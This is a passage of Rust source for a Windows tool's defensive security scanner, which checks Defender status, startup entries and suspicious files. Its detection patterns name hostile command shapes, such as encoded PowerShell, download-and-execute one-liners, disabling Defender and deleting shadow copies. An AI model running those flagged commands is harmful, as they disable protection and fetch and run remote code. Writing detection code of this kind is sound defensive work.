//! Local security review.
//!
//! Clovaya has no virus signature database and does not replace a real antivirus.
//! This module therefore reports **indicators**: observable facts about startup
//! entries, running processes, network connections and traffic-redirection
//! settings that are worth a human look. Every finding says what was observed,
//! how confident the check is, and what (if anything) Clovaya can undo.
//!
//! Everything here is read-only except the explicit remediation functions at the
//! bottom of the file, which are only reachable through a confirmed user action.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use serde::{Deserialize, Serialize};

use crate::model::{QuarantineBatch, QuarantineEntry};
use crate::util;

/// Checks this scan deliberately does not perform. Shown in the interface so the
/// user is never left thinking Clovaya is a virus scanner.
pub const NOT_CHECKED: &[&str] = &[
    "No virus signature database, so known malware is not detected by name.",
    "No real-time protection: nothing is watched between scans.",
    "No packet capture or content inspection: connections are seen, payloads are not.",
    "No DNS history, geo-location or threat-intelligence lookups. Nothing leaves this PC.",
    "No boot sector, firmware or memory inspection.",
    "No scan of other user profiles or offline disks.",
];

const MAX_FILE_FINDINGS: usize = 40;
const MAX_NETWORK_FINDINGS: usize = 60;
const MAX_PERSISTENCE_FINDINGS: usize = 80;

/// Names that are documented indicators of malicious activity. This is a short,
/// name-based list, not a signature database: it catches a few well-known
/// artefacts and nothing more.
const KNOWN_BAD_NAMES: &[&str] = &[
    // Scheduled task created by several botnet loaders.
    "bt jobs scraper",
];

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SecuritySeverity {
    #[default]
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl SecuritySeverity {
    pub fn label(self) -> &'static str {
        match self {
            Self::Info => "Info",
            Self::Low => "Low",
            Self::Medium => "Medium",
            Self::High => "High",
            Self::Critical => "Critical",
        }
    }
}

/// What Clovaya can offer for a finding. `Investigate` means "look at this
/// yourself"; Clovaya will not guess and will not delete it.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SecurityAction {
    QuarantineFile,
    RemoveAutorun,
    RemoveScheduledTask,
    ResetProxy,
    ResetHosts,
    StopProcess,
    OpenDefender,
    RunDefenderScan,
    #[default]
    Investigate,
}

impl SecurityAction {
    pub fn label(self) -> &'static str {
        match self {
            Self::QuarantineFile => "Quarantine file",
            Self::RemoveAutorun => "Remove startup entry",
            Self::RemoveScheduledTask => "Delete scheduled task",
            Self::ResetProxy => "Reset proxy settings",
            Self::ResetHosts => "Reset hosts file",
            Self::StopProcess => "End process",
            Self::OpenDefender => "Open Windows Security",
            Self::RunDefenderScan => "Run a Defender quick scan",
            Self::Investigate => "Investigate manually",
        }
    }
}

/// The exact item an action applies to. Without this Clovaya would have to
/// guess, and guessing is how the wrong file gets removed.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SecurityTarget {
    /// File path for a quarantinable file.
    pub path: Option<String>,
    /// Registry hive, key and value for a startup entry.
    pub hive: Option<String>,
    pub key: Option<String>,
    pub value: Option<String>,
    /// Full task name, including its folder, for a scheduled task.
    pub name: Option<String>,
    /// Process id for a running program.
    pub pid: Option<u32>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SecurityFinding {
    pub id: String,
    /// `defender`, `persistence`, `process`, `network`, `file` or `traffic`.
    pub category: String,
    pub severity: SecuritySeverity,
    pub title: String,
    /// The evidence: what was seen, and where.
    pub detail: String,
    pub path: Option<String>,
    pub command: Option<String>,
    /// Registry key, task name or other place the item lives.
    pub location: Option<String>,
    /// Remote address and port for network findings.
    pub remote: Option<String>,
    pub process: Option<String>,
    pub pid: Option<u32>,
    /// `High`, `Medium` or `Low`: how sure the check is, not how bad it is.
    pub confidence: String,
    pub action: SecurityAction,
    /// True when Clovaya has a reversible way to act on this finding.
    pub removable: bool,
    pub safety_note: Option<String>,
    /// What the action applies to.
    pub target: SecurityTarget,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SecurityCheck {
    pub name: String,
    /// `completed`, `partial` or `failed`.
    pub status: String,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DefenderDetection {
    pub threat: String,
    pub detected: String,
    pub resources: String,
    pub action_succeeded: bool,
    pub status: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct DefenderStatus {
    pub available: bool,
    pub antivirus_enabled: bool,
    pub realtime_enabled: bool,
    pub tamper_protected: bool,
    pub signature_updated: String,
    pub quick_scan_age_days: Option<u64>,
    pub full_scan_age_days: Option<u64>,
    pub detections: Vec<DefenderDetection>,
    pub note: String,
}

#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize)]
pub struct SecurityCounts {
    pub critical: u64,
    pub high: u64,
    pub medium: u64,
    pub low: u64,
    pub info: u64,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SecurityReport {
    pub id: String,
    pub started: String,
    pub finished: String,
    pub duration_ms: u64,
    pub findings: Vec<SecurityFinding>,
    pub defender: DefenderStatus,
    pub checks: Vec<SecurityCheck>,
    pub not_checked: Vec<String>,
    pub errors: Vec<String>,
    pub counts: SecurityCounts,
}

// ---------------------------------------------------------------------------
// Heuristics (pure, unit tested)
// ---------------------------------------------------------------------------

/// Folders that are **staging areas**: any account can write there, they are
/// emptied on a regular basis, and legitimate software rarely runs from them.
/// This is the strong "unusual place" signal.
pub fn is_staging_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase().replace('/', "\\");
    const MARKERS: &[&str] = &[
        "\\temp\\",
        "\\tmp\\",
        "\\downloads\\",
        "\\public\\",
        "\\recycle.bin\\",
        "\\windows\\temp\\",
    ];
    MARKERS.iter().any(|marker| lower.contains(marker))
}

/// Folders where per-user applications legitimately live. A program there is
/// only interesting when it is a script or an unsigned, unrecognised binary.
pub fn is_profile_app_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase().replace('/', "\\");
    const MARKERS: &[&str] = &["\\appdata\\", "\\roaming\\", "\\programdata\\"];
    MARKERS.iter().any(|marker| lower.contains(marker))
}

/// Script and loader extensions. These running from a user profile folder is a
/// much stronger signal than an ordinary application running from there.
pub fn is_script_file(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let Some(extension) = lower.rsplit('.').next() else {
        return false;
    };
    matches!(
        extension,
        "bat" | "cmd" | "ps1" | "vbs" | "js" | "jse" | "hta" | "scr" | "pif" | "com" | "wsf"
    )
}

/// Extracts the executable path from a command line, honouring quotes.
pub fn executable_from_command(command: &str) -> Option<String> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Some(rest) = trimmed.strip_prefix('"') {
        let end = rest.find('"')?;
        let exe = rest[..end].trim();
        return if exe.is_empty() {
            None
        } else {
            Some(exe.to_string())
        };
    }
    let exe = trimmed.split_whitespace().next()?.trim();
    if exe.is_empty() {
        None
    } else {
        Some(exe.to_string())
    }
}

/// Known command shapes that are strongly associated with malware or with
/// deliberate defence evasion. Returns the severity and a short reason.
pub fn suspicious_command(command: &str) -> Option<(SecuritySeverity, &'static str)> {
    let lower = command.to_ascii_lowercase();
    let has = |needle: &str| lower.contains(needle);

    if (has("powershell") || has("pwsh")) && (has("encodedcommand") || has(" -enc") || has("-e ")) {
        return Some((
            SecuritySeverity::High,
            "PowerShell running an encoded command hides what it does",
        ));
    }
    if has("frombase64string") || has("downloadstring") && has("iex") {
        return Some((
            SecuritySeverity::High,
            "PowerShell is decoding and running content it downloaded",
        ));
    }
    if has("invoke-expression") || has("(iex ") {
        return Some((
            SecuritySeverity::High,
            "PowerShell is running text as a command (Invoke-Expression)",
        ));
    }
    if has("invoke-webrequest") && (has("iex") || has("invoke-expression")) {
        return Some((
            SecuritySeverity::High,
            "PowerShell downloads a script and runs it immediately",
        ));
    }
    if has("mshta") && (has("http://") || has("https://") || has("javascript:")) {
        return Some((
            SecuritySeverity::High,
            "mshta is running a downloaded script",
        ));
    }
    if has("certutil") && has("-urlcache") {
        return Some((
            SecuritySeverity::High,
            "certutil is downloading a file over HTTP",
        ));
    }
    if has("rundll32") && (has("javascript:") || has("http://")) {
        return Some((
            SecuritySeverity::High,
            "rundll32 is running a downloaded script",
        ));
    }
    if has("regsvr32") && (has("/i:http") || has("/i:https") || has("/i:http")) {
        return Some((
            SecuritySeverity::High,
            "regsvr32 is loading a remote script",
        ));
    }
    if has("wmic") && has("call") && has("create") {
        return Some((
            SecuritySeverity::High,
            "WMIC is starting a process without a visible window",
        ));
    }
    if has("set-mppreference") && has("disable") {
        return Some((
            SecuritySeverity::Critical,
            "A command is trying to turn off antivirus protection",
        ));
    }
    if has("add-mppreference") && has("exclusion") {
        return Some((
            SecuritySeverity::Critical,
            "A command is adding an antivirus exclusion path",
        ));
    }
    if has("vssadmin") && has("delete") && has("shadow") {
        return Some((
            SecuritySeverity::High,
            "Shadow copies are being deleted, which removes a restore point",
        ));
    }
    if has("wevtutil") && has("cl") {
        return Some((
            SecuritySeverity::Medium,
            "The Windows event log is being cleared",
        ));
    }
    if has("bcdedit") {
        return Some((
            SecuritySeverity::Medium,
            "Boot configuration is being changed",
        ));
    }
    if has("bitsadmin") && has("/transfer") {
        return Some((
            SecuritySeverity::Medium,
            "A file is being downloaded with BITS",
        ));
    }
    if has("schtasks") && has("/create") {
        return Some((
            SecuritySeverity::Medium,
            "A scheduled task is being created",
        ));
    }
    if has("net ") && has("user") && has("/add") {
        return Some((
            SecuritySeverity::High,
            "A new local user account is being created",
        ));
    }
    if has("attrib") && has("+h") {
        return Some((SecuritySeverity::Low, "A file is being hidden"));
    }
    if has("curl") && has("|") && (has("iex") || has("invoke") || has("cmd")) {
        return Some((
            SecuritySeverity::High,
            "A downloaded script is piped straight into a shell",
        ));
    }
    if has("powershell") && (has("-w hidden") || has("-windowstyle hidden")) {
        return Some((
            SecuritySeverity::Medium,
            "PowerShell is running without a visible window",
        ));
    }
    None
}

/// True for routable IPv4 addresses. Used to tell "talking to the internet"
/// apart from "talking to this machine or the local network".
pub fn is_public_ipv4(ip: &str) -> bool {
    let parts: Vec<&str> = ip.trim().split('.').collect();
    if parts.len() != 4 {
        return false;
    }
    let mut octets = [0u16; 4];
    for (index, part) in parts.iter().enumerate() {
        let Ok(value) = part.parse::<u16>() else {
            return false;
        };
        if value > 255 {
            return false;
        }
        octets[index] = value;
    }
    match octets[0] {
        // Loopback, "this network", private ranges, link-local, carrier NAT.
        0 | 10 | 127 => false,
        100 if (64..128).contains(&octets[1]) => false,
        169 if octets[1] == 254 => false,
        172 if (16..32).contains(&octets[1]) => false,
        192 if octets[1] == 168 => false,
        198 if octets[1] == 18 || octets[1] == 19 => false,
        // Multicast, reserved and broadcast are not routable.
        224..=255 => false,
        _ => true,
    }
}

/// Ports commonly used by remote-access tools and manual stagers.
pub fn is_unusual_port(port: u16) -> bool {
    matches!(
        port,
        1337 | 4444 | 5555 | 6666 | 6667 | 9001 | 12345 | 31337 | 8888 | 666 | 1080 | 8081
    )
}

/// True for names that hide an executable behind a document extension.
pub fn has_double_extension(name: &str) -> bool {
    const EXECUTABLE: &[&str] = &[
        "exe", "scr", "bat", "cmd", "com", "pif", "ps1", "vbs", "js", "jar", "hta", "msi", "dll",
    ];
    /// Document and media types that are often used to disguise a program.
    const DISGUISE: &[&str] = &[
        "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "csv", "rtf", "jpg", "jpeg",
        "png", "gif", "bmp", "tif", "tiff", "mp3", "mp4", "avi", "mkv", "mov", "zip", "rar", "7z",
        "iso", "html", "htm", "xml", "json", "svg",
    ];
    let lower = name.to_ascii_lowercase();
    let mut parts = lower.rsplit('.');
    let last = parts.next().unwrap_or_default();
    if !EXECUTABLE.contains(&last) {
        return false;
    }
    let middle = parts.next().unwrap_or_default();
    // `invoice.pdf.exe` is suspicious; `installer.exe` and `setup v1.2.exe` are not.
    DISGUISE.contains(&middle) && parts.next().is_some()
}

// ---------------------------------------------------------------------------
// Scan
// ---------------------------------------------------------------------------

/// Runs every read-only check and returns the findings.
pub fn scan(progress: &dyn Fn(&str)) -> SecurityReport {
    let started_at = std::time::Instant::now();
    let mut report = SecurityReport {
        id: uuid::Uuid::new_v4().to_string(),
        started: util::now_iso(),
        not_checked: NOT_CHECKED.iter().map(|item| (*item).to_string()).collect(),
        ..Default::default()
    };

    progress("Reading Microsoft Defender status");
    check_defender(&mut report);

    progress("Reading startup and persistence entries");
    check_persistence(&mut report);

    progress("Reading running processes");
    let processes = read_processes();
    check_processes(&mut report, &processes);

    progress("Reading network connections");
    check_network(&mut report, &processes);

    progress("Reading proxy and hosts settings");
    check_traffic_redirection(&mut report);

    progress("Scanning user folders for dropped executables");
    check_files(&mut report);

    report.findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.category.cmp(&b.category))
            .then_with(|| a.title.cmp(&b.title))
    });
    report.counts = count_findings(&report.findings);
    report.finished = util::now_iso();
    report.duration_ms = started_at.elapsed().as_millis() as u64;
    report
}

fn count_findings(findings: &[SecurityFinding]) -> SecurityCounts {
    let mut counts = SecurityCounts::default();
    for finding in findings {
        match finding.severity {
            SecuritySeverity::Critical => counts.critical += 1,
            SecuritySeverity::High => counts.high += 1,
            SecuritySeverity::Medium => counts.medium += 1,
            SecuritySeverity::Low => counts.low += 1,
            SecuritySeverity::Info => counts.info += 1,
        }
    }
    counts
}

// ---------------------------------------------------------------------------
// Defender
// ---------------------------------------------------------------------------

fn check_defender(report: &mut SecurityReport) {
    let script = r#"
$status = Get-MpComputerStatus -ErrorAction SilentlyContinue
if (-not $status) { 'null'; exit }
[pscustomobject]@{
  AntivirusEnabled = $status.AntivirusEnabled
  RealTimeProtectionEnabled = $status.RealTimeProtectionEnabled
  IsTamperProtected = $status.IsTamperProtected
  SignatureUpdated = if ($status.AntivirusSignatureLastUpdated) { $status.AntivirusSignatureLastUpdated.ToString('yyyy-MM-dd HH:mm') } else { '' }
  QuickScanAge = $status.QuickScanAge
  FullScanAge = $status.FullScanAge
} | ConvertTo-Json -Compress
"#;
    let Some(value) = ps_json(script) else {
        report.checks.push(SecurityCheck {
            name: "Microsoft Defender status".into(),
            status: "failed".into(),
            detail: "Windows Defender did not answer. It may be disabled or replaced by another product."
                .into(),
        });
        report.defender.note = "Defender status could not be read on this PC.".into();
        return;
    };
    if value.is_null() {
        report.checks.push(SecurityCheck {
            name: "Microsoft Defender status".into(),
            status: "partial".into(),
            detail: "Microsoft Defender is not installed or is turned off on this PC.".into(),
        });
        report.defender.note =
            "Microsoft Defender did not report a status. Another security product may be installed."
                .into();
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "defender", "absent"]),
            category: "defender".into(),
            severity: SecuritySeverity::Medium,
            title: "Microsoft Defender did not report a status".into(),
            detail:
                "No Defender status was returned. Windows Security may be disabled, or another \
                     antivirus product may have taken over. Clovaya cannot confirm that this \
                     machine is being protected."
                    .into(),
            path: None,
            command: None,
            location: None,
            remote: None,
            process: None,
            pid: None,
            confidence: "High".into(),
            action: SecurityAction::OpenDefender,
            removable: false,
            safety_note: None,
            ..Default::default()
        });
        return;
    }

    let antivirus_enabled = value
        .get("AntivirusEnabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let realtime = value
        .get("RealTimeProtectionEnabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let tamper = value
        .get("IsTamperProtected")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let signature_updated = value
        .get("SignatureUpdated")
        .and_then(|v| v.as_str())
        .unwrap_or_default()
        .to_string();
    let quick_age = value
        .get("QuickScanAge")
        .and_then(|v| v.as_u64())
        .filter(|age| *age < 100_000);
    let full_age = value
        .get("FullScanAge")
        .and_then(|v| v.as_u64())
        .filter(|age| *age < 100_000);

    report.defender = DefenderStatus {
        available: true,
        antivirus_enabled,
        realtime_enabled: realtime,
        tamper_protected: tamper,
        signature_updated: signature_updated.clone(),
        quick_scan_age_days: quick_age,
        full_scan_age_days: full_age,
        detections: Vec::new(),
        note: String::new(),
    };

    // Recent detections reported by Defender itself.
    let detections_script = r#"
$names = @{}
foreach ($t in (Get-MpThreat -ErrorAction SilentlyContinue)) { $names[[string]$t.ThreatID] = $t.ThreatName }
@(Get-MpThreatDetection -ErrorAction SilentlyContinue | Select-Object -First 60 | ForEach-Object {
    $id = [string]$_.ThreatID
    [pscustomobject]@{
      threat = if ($names.ContainsKey($id)) { [string]$names[$id] } else { '' }
      threat_id = $id
      detected = [string]$_.InitialDetectionTime
      resources = ($_.Resources -join '; ')
      action = $_.ActionSuccess
      status = [string]$_.CurrentThreatExecutionStatusID
    }
  }) | ConvertTo-Json -Compress
"#;
    if let Some(value) = ps_json(detections_script) {
        let mut detections: Vec<DefenderDetection> = Vec::new();
        for item in as_array(&value) {
            let threat_id = item
                .get("threat_id")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .to_string();
            let threat = item
                .get("threat")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .trim()
                .to_string();
            let name = if threat.is_empty() {
                if threat_id.is_empty() {
                    "Unnamed detection".to_string()
                } else {
                    format!("Threat {threat_id}")
                }
            } else {
                threat
            };
            detections.push(DefenderDetection {
                threat: name,
                detected: item
                    .get("detected")
                    .and_then(|v| v.as_str())
                    .unwrap_or_default()
                    .to_string(),
                resources: item
                    .get("resources")
                    .and_then(|v| v.as_str())
                    .unwrap_or_default()
                    .to_string(),
                action_succeeded: item
                    .get("action")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false),
                status: item
                    .get("status")
                    .and_then(|v| v.as_str())
                    .unwrap_or_default()
                    .to_string(),
            });
        }
        // One finding per distinct threat and resource, newest first. Defender
        // history can repeat the same (threat, resources) pair with different
        // path casing, so compare case-insensitively.
        detections.sort_by(|a, b| b.detected.cmp(&a.detected));
        let mut seen: std::collections::HashSet<String> = std::collections::HashSet::new();
        let mut unique: Vec<DefenderDetection> = Vec::new();
        for detection in detections {
            let key = format!(
                "{}|{}",
                detection.threat.trim().to_ascii_lowercase(),
                detection.resources.trim().to_ascii_lowercase()
            );
            if !seen.insert(key) {
                continue;
            }
            unique.push(detection);
        }
        let total = unique.len();
        for detection in unique.iter().take(10) {
            report.defender.detections.push(detection.clone());
            report.findings.push(SecurityFinding {
                id: util::make_id(&[
                    "security",
                    "defender",
                    &detection.threat,
                    &detection.resources,
                ]),
                category: "defender".into(),
                severity: SecuritySeverity::Critical,
                title: format!("Microsoft Defender reported: {}", detection.threat),
                detail: format!(
                    "Defender recorded this detection{}. Affected resource: {}. Defender's own \
                     remediation {}.",
                    if detection.detected.is_empty() {
                        String::new()
                    } else {
                        format!(" on {}", detection.detected)
                    },
                    if detection.resources.is_empty() {
                        "not reported".to_string()
                    } else {
                        detection.resources.clone()
                    },
                    if detection.action_succeeded {
                        "succeeded".to_string()
                    } else {
                        "did not complete".to_string()
                    }
                ),
                path: (!detection.resources.is_empty()).then(|| detection.resources.clone()),
                command: None,
                location: None,
                remote: None,
                process: None,
                pid: None,
                confidence: "High".into(),
                action: SecurityAction::OpenDefender,
                removable: false,
                safety_note: Some(
                    "Clovaya does not remove threats itself. Open Windows Security to review the \
                     detection, run a scan and let Defender quarantine or remove it."
                        .into(),
                ),
                ..Default::default()
            });
        }
        if total > 10 {
            report.findings.push(SecurityFinding {
                id: util::make_id(&["security", "defender", "more"]),
                category: "defender".into(),
                severity: SecuritySeverity::Info,
                title: format!("Defender recorded {total} distinct detections in total"),
                detail:
                    "Clovaya lists the ten most recent distinct detections. Open Windows Security \
                     to see the full history and act on any of them."
                        .into(),
                path: None,
                command: None,
                location: None,
                remote: None,
                process: None,
                pid: None,
                confidence: "High".into(),
                action: SecurityAction::OpenDefender,
                removable: false,
                safety_note: None,
                ..Default::default()
            });
        }
    }

    if !antivirus_enabled {
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "defender", "disabled"]),
            category: "defender".into(),
            severity: SecuritySeverity::High,
            title: "Microsoft Defender reports antivirus is off".into(),
            detail: "Def answered but reports that antivirus protection is disabled.".into(),
            path: None,
            command: None,
            location: None,
            remote: None,
            process: None,
            pid: None,
            confidence: "High".into(),
            action: SecurityAction::OpenDefender,
            removable: false,
            safety_note: None,
            ..Default::default()
        });
    } else if !realtime {
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "defender", "no-realtime"]),
            category: "defender".into(),
            severity: SecuritySeverity::Medium,
            title: "Microsoft Defender real-time protection is off".into(),
            detail: "Antivirus is installed but real-time protection is switched off.".into(),
            path: None,
            command: None,
            location: None,
            remote: None,
            process: None,
            pid: None,
            confidence: "High".into(),
            action: SecurityAction::OpenDefender,
            removable: false,
            safety_note: None,
            ..Default::default()
        });
    }

    let signature_note = if signature_updated.is_empty() {
        "The signature version was not reported.".to_string()
    } else {
        format!("Signatures updated {signature_updated}.")
    };
    report.defender.note = signature_note;
    report.checks.push(SecurityCheck {
        name: "Microsoft Defender status".into(),
        status: "completed".into(),
        detail: format!(
            "Antivirus {}, real-time protection {}, {}. {} detection(s) in Defender's history.",
            if antivirus_enabled { "on" } else { "off" },
            if realtime { "on" } else { "off" },
            report.defender.note,
            report.defender.detections.len()
        ),
    });
}

// ---------------------------------------------------------------------------
// Persistence
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Default)]
struct StartupItem {
    location: String,
    name: String,
    command: String,
    kind: String,
    /// Set for registry values that Clovaya can back up and delete.
    registry: Option<(String, String, String)>,
    /// Full task name (folder included) for scheduled tasks.
    full_name: Option<String>,
}

fn check_persistence(report: &mut SecurityReport) {
    let items = read_startup_items(report);
    let mut findings = 0usize;
    let mut listed = 0usize;

    for item in &items {
        listed += 1;
        let Some((severity, reason)) = classify_persistence(item) else {
            continue;
        };
        if findings >= MAX_PERSISTENCE_FINDINGS {
            break;
        }
        findings += 1;
        let confidence = if KNOWN_BAD_NAMES
            .iter()
            .any(|known| item.name.to_ascii_lowercase().contains(known))
        {
            "High"
        } else if matches!(severity, SecuritySeverity::High) {
            "Medium"
        } else {
            "Low"
        };
        let (action, safety_note, removable) = match (&item.registry, item.kind.as_str()) {
            (Some(_), "Registry run entry") => (
                SecurityAction::RemoveAutorun,
                Some(
                    "The current value is written to the Clovaya backup folder before it is \
                     removed, so it can be restored by hand."
                        .into(),
                ),
                true,
            ),
            (Some(_), "Image File Execution Options debugger") => (
                SecurityAction::RemoveAutorun,
                Some(
                    "Only the debugger value is removed, and the old value is backed up first. \
                     The rest of the entry is left alone."
                        .into(),
                ),
                true,
            ),
            (Some(_), "AppInit_DLLs") => (
                SecurityAction::RemoveAutorun,
                Some(
                    "The DLL list is backed up before it is cleared, so it can be put back.".into(),
                ),
                true,
            ),
            (None, "scheduled task") => (
                SecurityAction::RemoveScheduledTask,
                Some(
                    "Clovaya saves the task definition to its backup folder before deleting the \
                     task, so it can be recreated by hand."
                        .into(),
                ),
                item.full_name.is_some(),
            ),
            _ => (
                SecurityAction::Investigate,
                Some(
                    "Clovaya leaves this value alone. It is a boot or sign-in value, and getting \
                     it wrong could stop Windows from starting."
                        .into(),
                ),
                false,
            ),
        };
        let target = match (&item.registry, &item.full_name) {
            (Some((hive, key, value)), _) => SecurityTarget {
                hive: Some(hive.clone()),
                key: Some(key.clone()),
                value: Some(value.clone()),
                ..Default::default()
            },
            (None, Some(name)) => SecurityTarget {
                name: Some(name.clone()),
                ..Default::default()
            },
            _ => SecurityTarget::default(),
        };
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "persistence", &item.location, &item.name]),
            category: "persistence".into(),
            severity,
            title: format!("{} runs at startup: {}", item.kind, item.name),
            detail: format!("{reason}\n\nCommand: {}", item.command),
            path: executable_from_command(&item.command),
            command: Some(item.command.clone()),
            location: Some(item.location.clone()),
            remote: None,
            process: None,
            pid: None,
            confidence: confidence.to_string(),
            action,
            removable,
            safety_note,
            target,
        });
    }

    report.checks.push(SecurityCheck {
        name: "Startup and persistence entries".into(),
        status: "completed".into(),
        detail: format!(
            "{listed} startup, service, task and system hook entries were read; {findings} of them \
             look unusual."
        ),
    });
}

fn classify_persistence(item: &StartupItem) -> Option<(SecuritySeverity, String)> {
    let lower_name = item.name.to_ascii_lowercase();
    if KNOWN_BAD_NAMES
        .iter()
        .any(|known| lower_name.contains(known))
    {
        return Some((
            SecuritySeverity::Critical,
            format!(
                "The name “{}” is a documented indicator of botnet and loader activity. It is not \
                 something ordinary software uses.",
                item.name
            ),
        ));
    }
    if let Some((severity, reason)) = suspicious_command(&item.command) {
        return Some((severity, reason.to_string()));
    }
    let exe = executable_from_command(&item.command).unwrap_or_default();
    if !exe.is_empty() && is_staging_path(&exe) {
        return Some((
            SecuritySeverity::High,
            format!(
                "The command runs from {}, a staging folder that is emptied regularly and that any \
                 account can write to. Legitimate software rarely starts from a temporary folder.",
                exe
            ),
        ));
    }
    if !exe.is_empty() && is_profile_app_path(&exe) && is_script_file(&exe) {
        return Some((
            SecuritySeverity::High,
            format!(
                "The command runs a script ({exe}) from a per-user application folder. Scripts \
                 in these folders are a common way for malware to start itself."
            ),
        ));
    }
    match item.kind.as_str() {
        "Image File Execution Options debugger" => Some((
            SecuritySeverity::High,
            "This tells Windows to launch a debugger for an executable. Malware uses it to run \
             code whenever a program starts. This is almost never legitimate."
                .into(),
        )),
        "Winlogon shell" => Some((
            SecuritySeverity::Critical,
            "The Windows shell was replaced. Windows will not start normally when this is set."
                .into(),
        )),
        "Winlogon userinit" => Some((
            SecuritySeverity::High,
            "The program run at every sign-in was changed.".into(),
        )),
        "WMI event consumer" => Some((
            SecuritySeverity::High,
            "A permanent WMI event subscription runs a command when an event fires. Legitimate \
             software rarely needs this."
                .into(),
        )),
        "AppInit_DLLs" => Some((
            SecuritySeverity::Medium,
            "A DLL is loaded into every program that starts.".into(),
        )),
        "Boot execute" => Some((
            SecuritySeverity::Medium,
            "The list of boot-time commands was changed.".into(),
        )),
        "LSA package" => Some((
            SecuritySeverity::Medium,
            "An extra authentication package is loaded at sign-in.".into(),
        )),
        _ => None,
    }
}

fn read_startup_items(report: &mut SecurityReport) -> Vec<StartupItem> {
    let mut items: Vec<StartupItem> = Vec::new();
    items.extend(read_run_keys());
    items.extend(read_startup_folders());
    items.extend(read_winlogon());
    items.extend(read_ifeo());
    items.extend(read_system_hooks());
    items.extend(read_scheduled_tasks(report));
    items.extend(read_services(report));
    items.extend(read_wmi_consumers(report));
    items
}

#[cfg(windows)]
fn read_run_keys() -> Vec<StartupItem> {
    use winreg::enums::*;
    use winreg::{HKEY, RegKey};

    let mut out = Vec::new();
    let locations: Vec<(HKEY, &str, &str)> = vec![
        (
            HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "HKLM",
        ),
        (
            HKEY_LOCAL_MACHINE,
            r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
            "HKLM (32-bit)",
        ),
        (
            HKEY_CURRENT_USER,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "HKCU",
        ),
        (
            HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
            "HKLM",
        ),
        (
            HKEY_CURRENT_USER,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
            "HKCU",
        ),
    ];
    for (hive, path, label) in locations {
        let Ok(key) = RegKey::predef(hive).open_subkey(path) else {
            continue;
        };
        for (name, value) in key.enum_values().flatten() {
            let command = value.to_string();
            if command.trim().is_empty() {
                continue;
            }
            out.push(StartupItem {
                location: format!("{label}\\{path}\\{name}"),
                name: name.clone(),
                command,
                kind: "Registry run entry".to_string(),
                registry: Some((label.to_string(), path.to_string(), name)),
                full_name: None,
            });
        }
    }
    out
}

#[cfg(not(windows))]
fn read_run_keys() -> Vec<StartupItem> {
    Vec::new()
}

fn read_startup_folders() -> Vec<StartupItem> {
    let mut out = Vec::new();
    let mut roots: Vec<PathBuf> = Vec::new();
    if let Ok(appdata) = std::env::var("APPDATA") {
        roots.push(
            PathBuf::from(appdata)
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup"),
        );
    }
    if let Ok(program_data) = std::env::var("ProgramData") {
        roots.push(
            PathBuf::from(program_data)
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup"),
        );
    }
    for root in roots {
        let Ok(entries) = fs::read_dir(&root) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().to_string();
            // Only executables and scripts are interesting here. Shortcuts and
            // desktop.ini are ordinary Windows files in these folders.
            let lower = name.to_ascii_lowercase();
            if lower == "desktop.ini" || lower.starts_with('.') {
                continue;
            }
            let extension = lower.rsplit('.').next().unwrap_or_default().to_string();
            const INTERESTING: &[&str] = &[
                "exe", "bat", "cmd", "scr", "vbs", "js", "jse", "hta", "ps1", "com", "pif", "wsf",
            ];
            if !INTERESTING.contains(&extension.as_str()) {
                continue;
            }
            out.push(StartupItem {
                location: format!("Startup folder: {}", path.display()),
                name: name.clone(),
                command: format!("\"{}\"", path.display()),
                kind: "Startup folder item".to_string(),
                registry: None,
                full_name: None,
            });
        }
    }
    out
}

#[cfg(windows)]
fn read_winlogon() -> Vec<StartupItem> {
    use winreg::RegKey;
    use winreg::enums::*;

    let mut out = Vec::new();
    let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE)
        .open_subkey(r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon")
    else {
        return out;
    };
    let expected_shell = "explorer.exe";
    if let Ok(shell) = key.get_value::<String, _>("Shell")
        && !shell.to_ascii_lowercase().contains(expected_shell)
    {
